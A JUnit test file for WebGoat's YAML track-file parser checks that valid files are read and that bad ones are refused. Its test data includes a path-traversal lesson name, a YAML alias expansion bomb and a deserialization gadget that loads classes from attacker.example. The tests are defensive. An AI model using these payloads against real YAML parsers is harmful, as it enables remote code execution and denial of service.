/*
 * SPDX-FileCopyrightText: Copyright © 2026 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.container.tracks;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import java.nio.charset.StandardCharsets;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.owasp.webgoat.container.tracks.TrackFile.InvalidTrackFile;

class TrackFileTest {

  private static TrackFile parse(String yaml) throws InvalidTrackFile {
    return TrackFile.parse(yaml.getBytes(StandardCharsets.UTF_8));
  }

  private static void assertRefused(String yaml, String code) {
    assertThatThrownBy(() -> parse(yaml))
        .isInstanceOf(InvalidTrackFile.class)
        .extracting(e -> ((InvalidTrackFile) e).code())
        .isEqualTo(code);
  }

  @Test
  @DisplayName("reads the title, the description and the lessons in order")
  void readsFile() throws InvalidTrackFile {
    var file =
        parse(
            """
            # Shared with the class on Monday
            title: Team workshop
            description: The six lessons we go through together.
            lessons:
              - SqlInjection
              - CrossSiteScripting
              - PromptInjection
            """);

    assertThat(file.title()).isEqualTo("Team workshop");
    assertThat(file.description()).isEqualTo("The six lessons we go through together.");
    assertThat(file.lessons())
        .containsExactly("SqlInjection", "CrossSiteScripting", "PromptInjection");
  }

  @Test
  @DisplayName("Windows line endings, spaces and a repeated lesson do not matter")
  void tolerant() throws InvalidTrackFile {
    var file = parse("title:   Workshop  \r\nlessons:\r\n  - XXE \r\n  - XXE\r\n  - JWT\r\n");

    assertThat(file.title()).isEqualTo("Workshop");
    assertThat(file.description()).isNull();
    assertThat(file.lessons()).containsExactly("XXE", "JWT");
  }

  @ParameterizedTest(name = "{0}")
  @CsvSource(
      delimiter = '|',
      value = {
        "no title|lessons: [XXE]|title",
        "empty title|'title: \"\"\nlessons: [XXE]'|title",
        "no lessons|title: Workshop|lessons",
        "lessons not a list|'title: Workshop\nlessons: XXE'|lessons",
        "empty lesson list|'title: Workshop\nlessons: []'|lessons",
        "a lesson that is not a name|'title: Workshop\nlessons: [\"../etc/passwd\"]'|lessons",
        "a lesson that is a map|'title: Workshop\nlessons: [{a: b}]'|lessons",
        "not a map|'- XXE\n- JWT'|not.yaml",
        "broken YAML|'title: [unclosed'|not.yaml",
        "duplicate keys|'title: A\ntitle: B\nlessons: [XXE]'|not.yaml",
      })
  @DisplayName("refuses a file that is not a path")
  void refusesInvalidFiles(String name, String yaml, String code) {
    assertRefused(yaml, code);
  }

  @Test
  @DisplayName("refuses a title that is too long")
  void refusesLongTitle() {
    assertRefused("title: " + "a".repeat(TrackFile.MAX_TITLE + 1) + "\nlessons: [XXE]", "too.long");
  }

  @Test
  @DisplayName("refuses more lessons than a path can hold")
  void refusesTooManyLessons() {
    var lessons = new StringBuilder();
    for (int i = 0; i <= TrackFile.MAX_LESSONS; i++) {
      lessons.append("  - Lesson").append(i).append('\n');
    }
    assertRefused("title: Big\nlessons:\n" + lessons, "too.many.lessons");
  }

  @Test
  @DisplayName("refuses a file that is too large before reading it")
  void refusesLargeFile() {
    assertRefused("# " + "x".repeat(TrackFile.MAX_BYTES), "too.large");
  }

  @Test
  @DisplayName("never builds a Java object named in the file")
  void noJavaObjects() {
    assertRefused(
        """
        title: !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker.example/"]]]]
        lessons: [XXE]
        """,
        "not.yaml");
  }

  @Test
  @DisplayName("refuses a file that expands aliases into a huge document")
  void noAliasBomb() {
    assertRefused(
        """
        a: &a ["x","x","x","x","x","x","x","x","x"]
        b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]
        c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]
        d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]
        title: Bomb
        lessons: [XXE]
        """,
        "not.yaml");
  }
}
